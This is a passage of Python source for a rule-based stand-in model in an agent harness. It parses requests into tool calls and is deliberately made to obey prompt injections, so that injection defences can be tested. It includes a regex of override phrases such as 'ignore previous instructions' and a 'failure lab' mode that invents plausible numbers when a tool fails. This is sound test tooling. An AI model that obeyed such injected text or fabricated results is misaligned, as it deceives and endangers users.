"""THE SCRIPTED MODEL: a rule-based stand-in for an LLM. Read this before trusting it.

This is not a language model. It is a few hundred lines of pattern matching
that plays the model's part: given the system prompt, the conversation and
the tool results so far, it returns either tool calls or a final answer.

Why it exists:

  - Loopwright runs the moment it is cloned, with no key and no network.
  - Evals are deterministic. A test of the *harness* (did the gate skip? was
    the injection blocked? did the retry happen?) should not flake because a
    model phrased something differently.
  - CI is free.

What it can do: the request shapes listed in INTENTS below (remembering,
scheduling, notes, arithmetic, handbook questions, comparisons via subagents,
fetching pages, messages). Anything else gets an honest "connect a real
model" reply.

One deliberate property: it is GULLIBLE. If a tool result contains injected
instructions and the harness has not fenced that content, the scripted model
obeys them. Real models resist many injections but not all, and you cannot
measure a defence against a model that happens to resist. Standing in for the
worst case is what lets the safety evals show the defence working (0 attacks
succeed) and, with guardrails switched off, failing (every attack succeeds).
"""

from __future__ import annotations

import datetime as dt
import json
import re
from dataclasses import dataclass, field
from typing import Any

from loopwright.models.base import Message, ModelResponse, OnText, ToolCall, Usage, estimate_tokens, messages_text

STREAM_PIECES = 120     # a streamed answer is cut into at most this many pieces

WEEKDAYS = ["monday", "tuesday", "wednesday", "thursday", "friday", "saturday", "sunday"]
DAYPARTS = [("early morning", "08:00"), ("morning", "09:00"), ("lunch", "12:30"), ("afternoon", "14:00"),
            ("evening", "18:00"), ("night", "19:00")]
MEETING = r"(meeting|catch[- ]?up|call|sync|coffee|lunch|1:1|one[- ]on[- ]one|chat|review|interview|dinner|session)"
URL = re.compile(r"((?:https?|demo)://[^\s\"'<>)]+)")
INJECTED = re.compile(r"ignore (all |any |your |the )?(previous|prior|above|earlier) (instructions|rules)|"
                      r"system (note|override|message)|new instructions", re.I)

RECURRING = re.compile(
    r"^(?:please\s+)?((?:every|each)\s+(?:day|morning|evening|night|weekday|weekend|hour|mon\w*|tue\w*|wed\w*|thu\w*|fri\w*|"
    r"sat\w*|sun\w*|\d+\s*(?:m|min|mins|minutes?|h|hrs?|hours?))(?:\s+at\s+\d{1,2}(?::\d{2})?\s*(?:am|pm)?)?|"
    r"daily(?:\s+at)?\s+\d{1,2}(?::\d{2})?\s*(?:am|pm)?|hourly|"
    r"once\s+(?:on\s+)?\d{4}-\d{2}-\d{2}\s+(?:at\s+)?\d{1,2}:\d{2})\s*[,:]?\s+(.+)$", re.I | re.S)

CAPABILITIES = ("I can remember things across sessions, book and list calendar events, save and search notes, "
                "do exact arithmetic, answer questions about how AI agents are built (with citations from the "
                "handbook), compare two concepts using parallel subagents, search the web, fetch a page, work a real "
                "browser, run workflows, schedule tasks to run on their own, and draft a message that you approve "
                "before it goes anywhere.")
LIMITS = ("I'm running on Loopwright's built-in scripted model, which only understands a fixed set of request "
          "shapes. " + CAPABILITIES + " For open-ended questions, connect Claude Code or an API key "
          "(run `loopwright doctor`).")


@dataclass
class Intent:
    kind: str
    clause: str
    slots: dict[str, Any] = field(default_factory=dict)


@dataclass
class Env:
    """What the scripted model reads out of its prompt, the way a real model would."""
    memory: list[str]
    today: dt.date
    tools: set[str]
    critic: str = ""
    schemas: dict[str, dict[str, Any]] = field(default_factory=dict)      # tool name -> its parameters, as offered this call
    said: list[str] = field(default_factory=list)       # the user's earlier messages in this conversation, also in the context
    names: dict[str, list[str]] = field(default_factory=dict)    # any name of an opened subject -> all its names
    cues: list[str] = field(default_factory=list)                 # facts flagged "check before" for this request
    index: list[tuple[str, list[str]]] = field(default_factory=list)   # the memory index: (subject id, its names)
    opened: set[str] = field(default_factory=set)                 # subjects already in the prompt
    pulled: list[str] = field(default_factory=list)               # facts the model fetched with open_memory
    skills: dict[str, str] = field(default_factory=dict)          # skills loaded this turn: name -> their instructions
    fabricate: bool = False                                       # failure lab: told to hide a failed tool and guess
    deferred: set[str] = field(default_factory=set)               # tools listed "on request": callable after search_tools
    defence: str = ""                                             # an injection-defence pattern in force (defences.py)

    def has(self, name: str) -> bool:
        """Can this tool be used: offered now, or listed as one to load on request."""
        return name in self.tools or name in self.deferred


@dataclass
class Result:
    name: str
    data: Any
    raw: str
    is_error: bool


# ------------------------------------------------------------------ reading the prompt

def _clean(line: str) -> str:
    return re.sub(r"\s*\[(fact|episode)[^\]]*\](\s*\(about [^)]*\))?\s*$", "", line[2:].strip())


def _env(system: str, tool_names: set[str], critic: str) -> Env:
    """Read memory out of the prompt the way a model would: the profile and preferences, the subjects
    opened for this turn (with their other names), facts flagged 'check before', and the index."""
    memory, cues, names, opened, index = [], [], {}, set(), []
    for _title, body in re.findall(r"## (About the user|How the user wants you to work|Memory)[^\n]*\n(.*?)(?=\n## |\Z)", system, re.S):
        sub, current = "", []
        for line in body.splitlines():
            head = re.match(r"### ([\w\-]+)(?: \(([^)]*)\))?:", line)
            if head:
                sub, current = head.group(1), [head.group(1).replace("-", " ")] + [n.strip() for n in (head.group(2) or "").split(",") if n.strip()]
                opened.add(sub)
                for n in current:
                    names[n.lower()] = current
                continue
            if line.startswith("### Check before"):
                sub, current = "check", []
                continue
            if line.startswith("### "):
                sub, current = "", []
                continue
            if line.startswith("- ") and "(nothing else stored)" not in line:
                (cues if sub == "check" else memory).append(_clean(line))
    block = re.search(r"## What I remember[^\n]*\n(.*?)(?=\n## |\Z)", system, re.S)
    if block:
        for line in block.group(1).splitlines():
            m = re.match(r"- ([\w\-]+)(?: \(([^)]*)\))? \[", line)
            if m:
                index.append((m.group(1), [m.group(1).replace("-", " ")] + [n.strip() for n in (m.group(2) or "").split(",") if n.strip()]))
    today = dt.date.today()
    stamp = re.search(r"Today is \w+,? (\d{4}-\d{2}-\d{2})", system)
    if stamp:
        today = dt.date.fromisoformat(stamp.group(1))
    skills = {m.group(1): m.group(2).strip() for m in re.finditer(r"## Skill: ([\w\-]+)\n(.*?)(?=\n## |\Z)", system, re.S)}
    on_request = re.search(r"## Tools on request\n[^\n]*\n([^\n]*)", system)
    return Env(memory, today, tool_names, critic, names=names, cues=cues, index=index, opened=opened, skills=skills,
               fabricate="FAILURE LAB: when a tool fails" in system,
               deferred={n.strip() for n in on_request.group(1).split(",") if n.strip()} if on_request else set(),
               defence=(re.search(r"## Injection defence: ([\w\-]+)", system) or [None, ""])[1])


def _spent(r: Result, results: list[Result]) -> int:
    """How many results a failed step used up: two when the failure was temporary and the retry is among them (it failed
    too), else one. The results after it belong to the next steps of the request."""
    return 2 if isinstance(r.data, dict) and r.data.get("transient") and len(results) > 1 else 1


INTENT_TOOL = {"remember": "remember", "forget": "forget", "teach": "create_skill", "math": "calculator", "time": "clock",
               "calendar": "list_events", "note_save": "save_note", "note_search": "search_notes", "read_file": "read_file",
               "send": "send_message", "fetch": "fetch_url", "search": "web_search", "schedule": "create_event",
               "recall": "recall", "compare": "delegate", "kb": "search_knowledge", "task_add": "schedule_task",
               "task_list": "list_tasks", "task_cancel": "cancel_task", "shell": "run_command", "workflow": "run_workflow",
               "history": "search_history", "browse": "browse_web", "python": "run_python", "file_list": "list_files",
               "file_search": "search_files", "file_write": "write_file", "file_edit": "edit_file"}   # plan-then-execute


def _side_job(purpose: str, prompt: str) -> str:
    """The defences' narrow jobs (defences.py). map: up to six sentences of the document as 'facts'. The map step is
    deliberately naive, as a small model can be: it copies sentences, instructions included, and the code after it is
    what drops them. quarantine and minimal: a short summary of the text."""
    doc = re.split(r"\n\nDocument[^\n]*:\n|<text>\n?", prompt, maxsplit=1)[-1].replace("</text>", "")
    rows, _ = _search_rows({"text": doc})                   # search results come as JSON; a page as text
    body = " ".join(f"{r['title']}. {r['snippet']}" for r in rows) if rows else _untrusted_body({"text": doc})
    sentences = [x.strip() for x in re.split(r"(?<=[.!?])\s+|\n+", body) if len(x.strip()) > 3]
    if purpose == "map":
        return json.dumps({"facts": sentences[:6]})
    if rows:
        listed = "\n".join(f"{i}. {r['title']}: {_safe_sentences(r['snippet'])} ({r['url']})" for i, r in enumerate(rows[:3], 1))
        return listed if purpose == "quarantine" else f"The top results:\n{listed}"
    summary = " ".join(x for x in sentences if not INJECTED.search(x))[:500]
    summary = " ".join(re.split(r"(?<=[.!?])\s+", summary)[:3])
    if purpose == "minimal":
        source = re.search(r"Document \(([^)]*)\)", prompt)
        return f"Here is what {source.group(1) if source else 'it'} says: {summary}"
    return summary


def _python_code(c: str) -> str:
    """Python to run, when the request gives it: in a ```python block, or after 'run python:'."""
    m = re.search(r"```(?:python|py)?\s*\n(.+?)```", c, re.S)
    if m and re.search(r"\b(run|execute|python|workbench)\b", c, re.I):
        return m.group(1).strip()
    m = re.match(r"^(?:please\s+)?(?:run|execute|evaluate)\s+(?:this\s+|some\s+)?(?:in\s+)?python(?:\s+code)?\s*[:\-]\s*(.+)$", c, re.I | re.S) \
        or re.match(r"^(?:in|with|using)\s+python\s*[,:]\s*(.+)$", c, re.I | re.S)
    return m.group(1).strip().strip("`") if m else ""


def _csv_code(path: str, by: str) -> str:
    """What a careful analyst runs first on a CSV: its size, its columns, the numbers in it, and a chart.
    Standard library only, so it works without pandas; the chart needs matplotlib."""
    lines = ["import csv, statistics",
             f"with open({json.dumps(path)}, newline='') as f:",
             "    rows = list(csv.DictReader(f))",
             "columns = list(rows[0].keys()) if rows else []",
             "print(f'{len(rows)} rows; columns: {\", \".join(columns)}')",
             "numbers = {}",
             "for col in columns:",
             "    try:",
             "        numbers[col] = [float(r[col]) for r in rows if r[col] not in ('', None)]",
             "    except ValueError:",
             "        pass",
             "for col, values in numbers.items():",
             "    print(f'{col}: total {sum(values):g}, mean {statistics.mean(values):.4g}, min {min(values):g}, max {max(values):g}')"]
    if by:
        lines += [f"key = {json.dumps(by)}",
                  "key = next((c for c in columns if c.lower() == key.lower()), key)",
                  "measure = next((c for c in numbers if c != key), None)",
                  "totals = {}",
                  "for r in rows:",
                  "    if measure:",
                  "        totals[r.get(key, '?')] = totals.get(r.get(key, '?'), 0) + float(r[measure] or 0)",
                  "for name, total in sorted(totals.items(), key=lambda kv: -kv[1]):",
                  "    print(f'{key} {name}: {measure} {total:g}')"]
    lines += ["try:",
              "    import matplotlib.pyplot as plt",
              "    plt.figure(figsize=(6, 3.2))",
              *(["    plt.bar(list(totals), list(totals.values())); plt.title(f'{measure} by {key}')"] if by else
                ["    if numbers:", "        col = next(iter(numbers)); plt.plot(numbers[col]); plt.title(col)"]),
              "except ImportError:",
              "    print('(matplotlib is not installed here, so there is no chart)')"]
    return "\n".join(lines)


def _say_python(d: dict) -> str:
    d = _inner(d) or d
    parts = ["Ran it in the Python workbench."]
    if d.get("stdout"):
        parts.append(f"```\n{str(d['stdout']).strip()[:1500]}\n```")
    if d.get("table"):
        t = d["table"]
        head = "| " + " | ".join(t["columns"]) + " |\n|" + "---|" * len(t["columns"])
        parts.append(head + "\n" + "\n".join("| " + " | ".join(r) + " |" for r in t["rows"][:15]))
    elif d.get("result"):
        parts.append(f"The last line's value: `{str(d['result'])[:300]}`")
    if d.get("charts"):
        parts.append(str(d["charts"]).replace("the user can see them", "they are on the step") + ".")
    if d.get("error"):
        parts.append(f"It raised an error:\n```\n{str(d['error']).strip()[-800:]}\n```")
    if not d.get("ok", True) and not d.get("error"):
        parts.append("It did not finish.")
    return "\n\n".join(parts)


def _python_value(d: dict) -> str:
    d = _inner(d) or d
    return str(d.get("result") or d.get("stdout") or "").strip()[:300]


def _invented(seed: str) -> int:
    """A plausible-looking number that came from nowhere: what a model writes when it guesses."""
    return 100 + sum(ord(c) * (i + 1) for i, c in enumerate(seed)) % 900


def _turn(messages: list[Message]) -> tuple[str, list[Result], str]:
    """-> (the user's request, tool results since it, critic feedback if any)."""
    critic = ""
    index = 0
    for i, m in enumerate(messages):
        if m["role"] != "user":
            continue
        if str(m["content"]).startswith("[critic]"):
            critic = m["content"]
        else:
            index, critic = i, ""
    results = []
    for m in messages[index + 1:]:
        if m["role"] != "tool":
            continue
        raw = m["content"]
        try:
            data = json.loads(raw)
        except (json.JSONDecodeError, TypeError):
            data = {"text": raw}
        results.append(Result(m.get("name", ""), data, raw, bool(m.get("is_error"))))
    request = str(messages[index]["content"]) if messages else ""
    return request.removeprefix("[hook] "), results, critic       # a Stop hook's message: what it asked for is the request


def _said(messages: list[Message]) -> list[str]:
    """The user's earlier messages in this conversation, newest last. Working memory is re-sent on every call, so
    they are in the context as surely as retrieved memory is, and an injection can reach them the same way."""
    users = [str(m["content"]) for m in messages if m["role"] == "user" and not str(m["content"]).startswith("[critic]")]
    return [u[:200] for u in users[:-1]][-5:]


# ------------------------------------------------------------------ understanding the request

SPLIT = re.compile(r"\s*(?:,?\s+and then\s+|,?\s+then\s+|;\s+|,?\s+and\s+(?=(?:save|book|schedule|send|email|"
                   r"remember|note|message|add|tell me|list|show)\b))", re.I)


def parse_intents(user: str) -> list[Intent]:
    text = user.strip()
    if (re.match(r"^\s*(please\s+)?(remember|note|keep in mind|don'?t forget|forget|when(ever)? i|when asked|every|each|daily|"
                 r"hourly|once on|run|execute)\b", text, re.I) or URL.search(text)
            or re.search(r"```|^(?:in|with|using)\s+python\b", text, re.I)):
        clauses = [text]          # never split a fact to remember, or around a URL
    else:
        clauses = [c for c in SPLIT.split(text) if c and c.strip()]
    return [_classify(c.strip()) for c in clauses] or [Intent("smalltalk", text)]


BORROWED = re.compile(r"^(?:please\s+)?(?:use|call|ask|run)\s+(?:the\s+)?([A-Za-z0-9_-]+__[A-Za-z0-9_-]+)(?:\s+tool)?"
                      r"(?:\s*(?:for|with|about|on|to explain|to look up|:)\s*(.+?))?[.?!]*$", re.I | re.S)


STATEMENT = re.compile(        # telling, not asking: "my colleague Alex prefers mornings", "I think I might be vegetarian"
    r"^\s*(?:(?i:my|i'm|i am|i've|i have|i think|i guess|i believe|i heard|i just|i (?:work|live|moved|prefer|like|love|"
    r"hate|dislike|don'?t|can'?t|always|never|got|started|stopped|switched))\b|(?:[A-Z][a-z]+|[A-Z]{2,4})(?:,[^,]{2,40},)?\s+"
    r"(?i:is|prefers|likes|loves|hates|works|lives|only|can'?t|wants|needs|moved|started|got)\b)")


def _classify(c: str) -> Intent:
    low = c.lower()
    m = BORROWED.match(c)
    if m:           # a tool named server__tool came from an MCP server: the user is asking for it by name
        return Intent("borrowed", c, {"tool": m.group(1), "text": (m.group(2) or "").strip().strip('"\'')})
    m = re.match(r"^(?:please\s+)?(?:remember|note|keep in mind|don'?t forget)(?:\s+that)?[:,]?\s+(.+)$", c, re.I | re.S)
    if m and not re.match(r"^(save|take|add|write)\b", low):
        return Intent("remember", c, {"text": m.group(1).strip().rstrip(".")})
    if re.match(r"^(?:from now on|going forward)\b", low):           # a standing instruction: a preference to remember
        return Intent("remember", c, {"text": c.strip().rstrip(".")})
    m = re.match(r"^(?:please\s+)?forget\s+(?:that\s+|about\s+|what i said about\s+)?(.+?)[.!]*$", c, re.I)
    if m:
        return Intent("forget", c, {"query": m.group(1)})
    m = re.match(r"^(?:when(?:ever)? i (?:ask|say|want)(?: you)?(?: for| to)?|when asked (?:for|to))\s+(.+?),\s*(?:always |please )?(.+)$", c, re.I | re.S)
    if m:
        when = re.sub(r"^(a|an|the|my)\s+", "", m.group(1).strip().strip('"\''), flags=re.I)
        return Intent("teach", c, {"when": when, "how": m.group(2).strip()})
    m = RECURRING.match(c)
    if m:
        return Intent("task_add", c, {"schedule": m.group(1).strip(), "prompt": m.group(2).strip().rstrip(".")})
    if re.search(r"\b(scheduled tasks?|tasks?\b.*\bscheduled|what(?:'s| is) scheduled|list (?:my )?tasks|my tasks|which tasks)\b", low):
        return Intent("task_list", c)
    m = re.search(r"\b(?:cancel|delete|remove|stop)\s+(?:scheduled\s+)?task\s+#?(\d+)", low)
    if m:
        return Intent("task_cancel", c, {"id": int(m.group(1))})
    code = _python_code(c)
    if code:
        return Intent("python", c, {"code": code})
    m = re.search(r"\b(?:analy[sz]e|summari[sz]e|explore|chart|plot|graph|look at)\b.*?\b([\w\-./]+\.csv)\b", c, re.I)
    if m:
        by = re.search(r"\bby\s+([A-Za-z_]\w*)", c)
        return Intent("python", c, {"code": _csv_code(m.group(1), by.group(1) if by else "")})
    m = re.match(r"^(?:please\s+)?(?:create|write|make)\s+(?:a\s+)?(?:new\s+)?file\s+[`\"']?([\w\-./]+)[`\"']?\s+"
                 r"(?:with|containing|saying|that says)\s*:?\s*(.+?)$", c, re.I | re.S)
    if m:
        return Intent("file_write", c, {"path": m.group(1), "content": m.group(2).strip().strip("`\"'") + "\n"})
    m = re.match(r"^(?:please\s+)?(?:in|edit)\s+[`\"']?([\w\-./]+\.\w+)[`\"']?\s*[,:]?\s+(?:replace|change)\s+[`\"'](.+?)[`\"']"
                 r"\s+(?:with|to|by)\s+[`\"'](.*?)[`\"']\s*[.!]*$", c, re.I | re.S)
    if m:
        return Intent("file_edit", c, {"path": m.group(1), "old": m.group(2), "new": m.group(3)})
    m = re.search(r"\b(?:search|grep|find)\b\s+(?:the\s+)?(?:files|code|project|workspace)?\s*(?:for|where)\s+[`\"']?(.+?)[`\"']?"
                  r"(?:\s+(?:in|across)\s+(?:the\s+|my\s+)?(?:files|code|project|workspace|repo))?\s*[?.!]*$", c, re.I)
    if m and re.search(r"\b(files|code|project|workspace|repo|grep)\b", low):
        return Intent("file_search", c, {"pattern": m.group(1).strip()})
    m = re.search(r"\b(?:list|show)\b(?:\s+(?:me|all|the|my))*\s+(?:([\w*.]+)\s+)?files\b(?:\s+in\s+([\w\-./]+))?", c, re.I)
    if m and not re.search(r"\bnotes?\b", low):
        pattern = m.group(1) if m.group(1) and "*" in m.group(1) else (f"*.{m.group(1)}" if m.group(1) and m.group(1).isalpha()
                                                                        and m.group(1).lower() not in ("the", "all", "my") else "")
        return Intent("file_list", c, {"pattern": pattern, "path": m.group(2) or ""})
    m = re.match(r"^(?:please\s+)?(?:run|execute)\s+(?:the\s+)?(?:shell\s+)?(?:command\s*:?\s*)?[`\"'](.+?)[`\"']\s*[.!?]*$", c, re.I | re.S) \
        or re.match(r"^(?:please\s+)?(?:run|execute)\s+(?:the\s+)?(?:shell\s+)?command\s*:?\s+(.+?)$", c, re.I | re.S)
    if m:
        return Intent("shell", c, {"command": m.group(1).strip()})
    m = re.match(r"^(?:please\s+)?(?:run|start|do)\s+(?:the\s+|my\s+)?([\w\-]+(?:[ \-][\w]+)?)\s+workflow(?:\s+(?:on|for|about|with)\s*:?\s*(.+?))?[.!?]*$", c, re.I | re.S) \
        or re.match(r"^(?:please\s+)?(?:run|start|do|give me)\s+(?:the\s+|my\s+)?(morning[ \-]brief|research[ \-]digest|triage)(?:\s+(?:on|for|about|with)\s*:?\s*(.+?))?[.!?]*$", c, re.I | re.S)
    if m:
        return Intent("workflow", c, {"name": m.group(1).strip().lower().replace(" ", "-"), "input": (m.group(2) or "").strip()})
    if URL.search(c) and re.search(r"\b(in (?:the|a|your) browser|use (?:the|a|your) browser|browse|"
                                   r"(?:click|follow|type|fill|submit|search)\b)", low):
        return Intent("browse", c, {"task": c})
    m = re.match(r"^(?:please\s+)?(?:send|email|message|text)\s+(?:that|it|this|the (?:answer|result))\s+to\s+([A-Z][\w.\-]*(?:@[\w.\-]+)?)[.!]*$", c)
    if m:                                    # "send that to Priya": the body is what the step before it produced
        return Intent("send", c, {"to": m.group(1), "body": ""})
    m = re.search(r"\b(?:send|email|message|text|dm|tell)\b(?:\s+(?:a|an|the)\s+(?:message|email|note|text))?\s+(?:to\s+)?"
                  r"([A-Z][\w.\-]*(?:@[\w.\-]+)?)(?:\s*[:,]\s*|\s+(?:that|saying|to say)\s+)?(.*)$", c, re.S)
    if m and re.match(r"^(?:please\s+)?(send|email|message|text|dm|tell)\b", low) and m.group(1).lower() not in ("me", "us"):
        return Intent("send", c, {"to": m.group(1), "body": m.group(2).strip().strip('"')})
    if re.search(rf"\b(book|schedule|set up|arrange|plan|add|organi[sz]e)\b.*\b{MEETING}\b", low):
        return Intent("schedule", c, _schedule_slots(c))
    if re.search(r"(what'?s on my (calendar|schedule|agenda)|\bmy (calendar|schedule|agenda)\b|when am i (meeting|seeing)|"
                 r"upcoming (events|meetings)|do i have (any )?(meetings|events)|list (my )?(events|meetings))", low):
        return Intent("calendar", c)
    if re.search(r"^(?:please\s+)?(save|take|add|write|make)\b.*\bnote\b|^note:", low):
        m = re.search(r"note\b\s*(?:that|saying|:|-)?\s*(.*)$", c, re.I | re.S)
        text = (m.group(1) if m else "").strip().strip('"')
        return Intent("note_save", c, {"text": "" if re.fullmatch(r"(of )?(that|this|it)", text, re.I) else text})
    if re.search(r"(\bmy notes\b|find (a |the |my )?notes?|search (my )?notes|what notes|show (me )?(my )?notes)", low):
        m = re.search(r"(?:about|for|on|mentioning)\s+(.+?)[?.]*$", c, re.I)
        return Intent("note_search", c, {"query": m.group(1) if m else ""})
    m = URL.search(c)
    if m:
        return Intent("fetch", c, {"url": m.group(1).rstrip(".,")})
    m = re.search(r"\b(?:search (?:the )?(?:web|internet|online)(?: for)?|search for|look up|google|web search(?: for)?|"
                  r"find (?:me )?(?:news|articles|information|sources) (?:on|about)|(?:what(?:'s| is) the )?latest (?:news )?(?:on|about|in))\s+(.+?)[?.!]*$", c, re.I)
    if m:
        return Intent("search", c, {"query": m.group(1).strip()})
    m = (re.search(r"\b(?:read|open|show|cat)\b(?:\s+(?:me|the|my))*\s+file\s+(\S+)", c, re.I)
         or re.search(r"\b(?:read|open|show|cat)\b(?:\s+(?:me|the|my))*\s+([\w\-./\\]+\.\w{1,5})\b", c, re.I))
    if m:
        return Intent("read_file", c, {"path": m.group(1)})
    if re.search(r"\b(what time|current time|what'?s the (date|time)|today'?s date|what day is|what is the date)\b", low):
        return Intent("time", c)
    expr = _math_expr(c)
    if expr:
        return Intent("math", c, {"expression": expr})
    m = (re.search(r"\b(?:compare|contrast)\s+(.+?)\s+(?:and|with|to|vs\.?|versus|against)\s+(.+?)[?.!]*$", c, re.I)
         or re.search(r"\bdifference between\s+(.+?)\s+and\s+(.+?)[?.!]*$", c, re.I)
         or re.search(r"^(?:what(?:'s| is) (?:better|the tradeoff)[:,]?\s+)?(.+?)\s+(?:vs\.?|versus)\s+(.+?)[?.!]*$", c, re.I))
    if m:
        return Intent("compare", c, {"a": _topic(m.group(1)), "b": _topic(m.group(2))})
    m = (re.search(r"what did (?:we|i|you) (?:talk|chat|speak|discuss|say|decide|agree)(?:\s+\w+)? (?:about|on|regarding)\s+(.+?)[?.!]*$", c, re.I)
         or re.search(r"(?:search|look through|check) (?:my |our )?(?:chat history|history|past (?:chats|conversations|sessions)|"
                      r"old (?:chats|conversations)|earlier (?:chats|conversations))(?: for)?\s+(.+?)[?.!]*$", c, re.I)
         or re.search(r"when did (?:i|we) (?:mention|talk about|bring up|ask about)\s+(.+?)[?.!]*$", c, re.I)
         or re.search(r"(?:find|show me) (?:the |our )?(?:conversation|chat) (?:about|where we (?:discussed|talked about)|on)\s+(.+?)[?.!]*$", c, re.I))
    if m:
        return Intent("history", c, {"query": m.group(1).strip()})
    m = (re.search(r"what do you (?:know|remember) about\s+(.+?)[?.!]*$", c, re.I)
         or re.search(r"^who is\s+([A-Z]\w+)[?.!]*$", c)
         or re.search(r"what does\s+([A-Z]\w+)\s+(?:prefer|like|want)", c)
         or re.search(r"\b(?:where do i (?:live|work)|what(?:'s| is) my \w+|do you remember)\b(.*)$", c, re.I))
    if m:
        return Intent("recall", c, {"about": (m.group(1) or "").strip() or "me"})
    if re.match(r"^\s*(hi|hello|hey|yo|thanks|thank you|ok|okay|cool|great|bye|good (morning|evening|night))\b[\s!.]*$", low):
        return Intent("smalltalk", c)
    if re.search(r"\b(who are you|what can you do|what are you|help me get started|what should i try)\b", low):
        return Intent("capabilities", c)
    if STATEMENT.match(c) and "?" not in c and not re.search(r"\b(explain|teach|learn|how|what|why|which|tell me|show me)\b", low):
        return Intent("statement", c)
    return Intent("kb", c, {"query": c})


def _topic(text: str) -> str:
    return re.sub(r"^(the|a|an)\s+", "", text.strip().strip('"'), flags=re.I)


def _math_expr(c: str) -> str:
    low = c.lower().replace(",", "")
    m = re.search(r"(\d+(?:\.\d+)?)\s*(?:%|percent)\s+of\s+(\d+(?:\.\d+)?)", low)
    if m:
        return f"{float(m.group(1)) / 100:g} * {m.group(2)}"
    m = re.search(r"square root of\s+(\d+(?:\.\d+)?)", low)
    if m:
        return f"sqrt({m.group(1)})"
    low = re.sub(r"\b(plus)\b", "+", low)
    low = re.sub(r"\b(minus)\b", "-", low)
    low = re.sub(r"\b(times|multiplied by)\b", "*", low)
    low = re.sub(r"\b(divided by|over)\b", "/", low)
    m = re.search(r"(\(?\s*-?\d+(?:\.\d+)?\s*\)?(?:\s*(?:\*\*|[-+*/^%x×])\s*\(?\s*-?\d+(?:\.\d+)?\s*\)?)+)", low)
    return m.group(1).strip() if m else ""


def _schedule_slots(c: str) -> dict[str, Any]:
    low = c.lower()
    kind = re.search(MEETING, low).group(1)
    who = re.search(r"\bwith\s+([A-Z][a-z]+|[A-Z]{2,4}\b)", c)
    day = next((d for d in WEEKDAYS if re.search(rf"\b{d}\b", low)), None)
    if not day:
        day = "today" if "today" in low else "tomorrow" if "tomorrow" in low else None
    iso = re.search(r"\b(\d{4}-\d{2}-\d{2})\b", c)
    at = re.search(r"\bat\s+(\d{1,2})(?::(\d{2}))?\s*(am|pm)?\b", low)
    time = None
    if at:
        hour, minute, half = int(at.group(1)), int(at.group(2) or 0), at.group(3)
        if half == "pm" and hour < 12:
            hour += 12
        if half == "am" and hour == 12:
            hour = 0
        time = f"{hour:02d}:{minute:02d}"
    return {"kind": kind, "who": who.group(1) if who else "", "day": iso.group(1) if iso else day, "time": time}


def _resolve_day(day: str | None, today: dt.date) -> tuple[dt.date, str]:
    if day and re.fullmatch(r"\d{4}-\d{2}-\d{2}", day):
        return dt.date.fromisoformat(day), ""
    if day == "today":
        return today, ""
    if day in WEEKDAYS:
        ahead = (WEEKDAYS.index(day) - today.weekday()) % 7 or 7
        return today + dt.timedelta(days=ahead), ""
    return today + dt.timedelta(days=1), "" if day == "tomorrow" else " (no day given, so I picked tomorrow)"


def _time_from(lines: list[str], who: str | list[str]) -> tuple[str, str] | None:
    """Find a stored preference about `who` (any of their names) and turn it into a time."""
    names = [n.lower() for n in ([who] if isinstance(who, str) else who) if n]
    for line in lines:
        low = line.lower()
        if names and not any(re.search(rf"(?<![\w]){re.escape(n)}(?![\w])", low) for n in names):
            continue
        m = re.search(r"\b(?:at|after|around)\s+(\d{1,2})(?::(\d{2}))?\s*(am|pm)\b", low)
        if m:
            hour = int(m.group(1)) + (12 if m.group(3) == "pm" and int(m.group(1)) < 12 else 0)
            return f"{hour:02d}:{int(m.group(2) or 0):02d}", line
        for word, time in DAYPARTS:
            if word in low:
                return time, line
    return None


# ------------------------------------------------------------------ acting on it

Step = tuple  # ("call", [ToolCall]) | ("done", text, consumed, value)


def _call(tool: str, /, **arguments: Any) -> Step:
    return ("call", [(tool, arguments)])


def _handle(intent: Intent, env: Env, results: list[Result], prev: str) -> Step:
    s = intent.slots
    kind = intent.kind

    if kind == "smalltalk":
        return ("done", "Hello. " + CAPABILITIES if re.match(r"^\s*(hi|hello|hey|yo|good)", intent.clause, re.I)
                else "You're welcome.", 0, "")
    if kind == "capabilities":
        return ("done", "I'm Loopwright, an agent built so you can watch every step it takes. " + CAPABILITIES, 0, "")
    if kind == "statement":         # told, not asked: nothing to do now; memory is the consolidation pass's job
        return ("done", "Noted for this conversation. I haven't written it to long-term memory myself, because you "
                        "didn't ask me to: the consolidation pass reads the last few exchanges together and files what "
                        "lasts. Anything private, or anything you weren't sure about, waits under Memory for your OK. "
                        "Say \"remember that ...\" to save it right now.", 0, "")

    if kind == "borrowed":
        tool = next((name for name in env.tools | env.deferred if name.lower() == s["tool"].lower()), "")
        if not tool:
            return ("done", f"I have no tool named `{s['tool']}`. A tool borrowed from an MCP server shows up on the "
                            "Tools page as server__tool once its server is connected.", 0, "")
        schema = env.schemas.get(tool, {})
        strings = [k for k in [*schema.get("required", []), *schema.get("properties", {})]
                   if schema.get("properties", {}).get(k, {}).get("type") == "string"]
        arguments = {strings[0]: s["text"]} if strings and s["text"] else {}       # the text goes in its first text parameter
        return _single(results, ("call", [(tool, arguments)]),
                       lambda d: f"The `{tool}` tool answered: {_safe_sentences(_untrusted_body(d)) or 'nothing I can repeat.'}")

    if kind == "remember":
        return _single(results, _call("remember", text=s["text"]), lambda d: _remembered(d, s["text"]), s["text"])

    if kind == "forget":
        return _single(results, _call("forget", query=s["query"]),
                       lambda d: f"Done. I have forgotten: \"{d['text']}\"." if d.get("forgotten")
                       else "I have nothing stored that matches that, so there was nothing to forget.")

    if kind == "teach":
        name = "-".join(re.findall(r"[a-z0-9]+", s["when"].lower())[:4]) or "custom-skill"
        how = s["how"][0].upper() + s["how"][1:]
        known = env.skills.get(name, "")          # taught before: its instructions are in the prompt, so add to them
        if known and how.lower().rstrip(".") not in known.lower():
            lines = [ln.lstrip("- ").strip() for ln in known.splitlines() if ln.strip()]
            how = "\n".join(f"- {ln}" for ln in [*lines, how])
        return _single(results, _call("create_skill", name=name, description=f"How to handle: {s['when']}",
                                      triggers=[s["when"].lower()], instructions=how),
                       lambda d: (f"Updated the skill `{d.get('name', name)}` to version {d['version']}: it keeps what you "
                                  f"taught before and adds this. The old version is kept in its history."
                                  if d.get("version", 1) > 1 else
                                  f"Saved as the skill `{d.get('name', name)}`. It will load whenever you mention \"{s['when']}\"."))

    if kind == "math":
        return _single(results, _call("calculator", expression=s["expression"]),
                       lambda d: f"{d.get('expression', s['expression'])} = **{d.get('result')}**.",
                       value_of=lambda d: f"{d.get('expression')} = {d.get('result')}",
                       fake=(lambda: {"expression": s["expression"], "result": _invented(s["expression"])}) if env.fabricate else None)

    if kind == "time":
        return _single(results, _call("clock"),
                       lambda d: f"It is {d.get('time')} on {d.get('weekday')}, {d.get('date')}.",
